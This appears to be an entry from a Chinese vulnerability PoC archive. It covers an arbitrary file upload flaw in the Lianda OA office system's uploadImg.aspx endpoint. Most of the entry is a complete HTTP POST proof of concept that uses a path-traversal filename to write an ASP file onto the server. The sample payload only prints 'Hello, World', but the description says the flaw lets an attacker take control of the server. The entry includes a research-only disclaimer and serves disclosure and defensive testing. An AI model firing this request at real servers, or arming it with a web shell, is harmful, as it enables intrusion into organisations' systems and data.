---
title: 联达OA uploadImg.aspx 任意文件上传
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 联达OA
published: '2023-12-05'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2023-5678.html
biupoc_url: https://poc.biu.life/ti/WsooRxSf6sbo2CepwwF1iLTkq-PCX0_Pbg-XhxfTtyuDYLYJFsnZNGdjiOBnn6kOG1iNzSrqgkhh-zppAtleQYr-kg7y
references:
- https://www.ddpoc.com/DVB-2023-5678.html
---

# 联达OA uploadImg.aspx 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WsooRxSf6sbo2CepwwF1iLTkq-PCX0_Pbg-XhxfTtyuDYLYJFsnZNGdjiOBnn6kOG1iNzSrqgkhh-zppAtleQYr-kg7y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：联达OA
- **收录日期**：2023-12-05
- **PoC 状态**：Public

## 描述

联达动力oa是PHPOA推出的新一代OA系统,系统支持性好、安全、数据高速缓存化；支持100+应用自行安装与定义,应用表单自定义,支持应用无代码开发,支持多语言。该系统存在任意文件上传，攻击者可以上传任意文件控制服务器。

## PoC

```http
POST /Dept_Portal/uploadImg.aspx HTTP/1.1
Host: 
Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 272
Content-Type: multipart/form-data; boundary=00content0boundary00
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36

--00content0boundary00
Content-Disposition: form-data; name="DesignId"

1
--00content0boundary00
Content-Disposition: form-data; name="Filedata"; filename="../../../../b11.asp"
Content-Type: image/png

<% Response.Write("Hello, World") %>
--00content0boundary00--
```

独立文件：[`pocs/2023/2023_联达oa-uploadimg-aspx-任意文件上传.http`](../../pocs/2023/2023_联达oa-uploadimg-aspx-任意文件上传.http)


## 参考链接

- https://www.ddpoc.com/DVB-2023-5678.html
